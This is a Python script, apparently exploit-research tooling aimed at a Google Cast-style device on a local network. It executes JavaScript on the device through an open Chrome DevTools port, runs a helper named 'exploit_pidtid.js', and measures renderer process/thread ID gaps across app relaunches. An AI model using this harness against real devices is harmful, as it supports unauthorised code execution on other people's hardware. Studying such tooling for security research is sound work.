import subprocess, re, json, time, sys
IP='192.168.9.96'
def run(cmd,t=25):
    try: return subprocess.run(cmd,shell=True,capture_output=True,text=True,timeout=t).stdout
    except subprocess.TimeoutExpired: return ''
def cdp_ok(): return run("curl -s -m 2 http://%s:9222/json"%IP,3).strip().startswith('[')
def procs():
    out=run("timeout 15 node /tmp/getprocessinfo.mjs",16)
    try: return json.loads(out.strip().splitlines()[-1])
    except Exception: return None
def busy(ms=700):
    run('timeout 20 node /tmp/cdp_eval.mjs "(function(){var t=Date.now(),s=0;while(Date.now()-t<%d){s+=Math.sqrt(s+1)}return s})()"'%ms,21)
def pidtid(n=20):
    for _ in range(n):
        out=run('timeout 12 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"',13)
        m=re.search(r'ret=(\d+)',out)
        if m: return int(m.group(1))
        time.sleep(0.4)
    return None
def measure():
    s1=procs()
    if not s1: return None
    busy(); r=pidtid(); s2=procs() or []
    ours=None;best=0
    for a in s2:
        o=[x for x in s1 if x['id']==a['id']]
        d=a['cpuTime']-(o[0]['cpuTime'] if o else 0)
        if a['type']=='renderer' and d>best and d>0.3: best=d; ours=a['id']
    P=(r>>16) if r else None
    return {'P':P,'G':ours,'gap':((P-ours)%4096) if (P and ours) else None,'cpu':round(best,2)}
def relaunch():
    run('timeout 25 python3 /tmp/cast_relaunch.py >/dev/null 2>&1',27)
    for _ in range(20):
        time.sleep(1)
        if cdp_ok(): return True
    return False
def eureka(n):
    for _ in range(n): run("curl -s -m 3 -o /dev/null 'http://%s:8008/setup/eureka_info'"%IP,4)
if __name__=='__main__':
    mode=sys.argv[1]; n=int(sys.argv[2]) if len(sys.argv)>2 else 0
    if not cdp_ok(): relaunch(); time.sleep(1)
    a=measure()
    if mode=='eur': eureka(n)
    ok=relaunch(); time.sleep(1.5)
    b=measure()
    d=((a['gap']-b['gap'])%4096) if (a and b and a.get('gap') is not None and b.get('gap') is not None) else None
    print(json.dumps({'mode':mode,'n':n,'before':a,'after':b,'ok':ok,'dgap':d,'dP':(b['P']-a['P']) if a.get('P') and b.get('P') else None,'dG':(b['G']-a['G']) if a.get('G') and b.get('G') else None}))
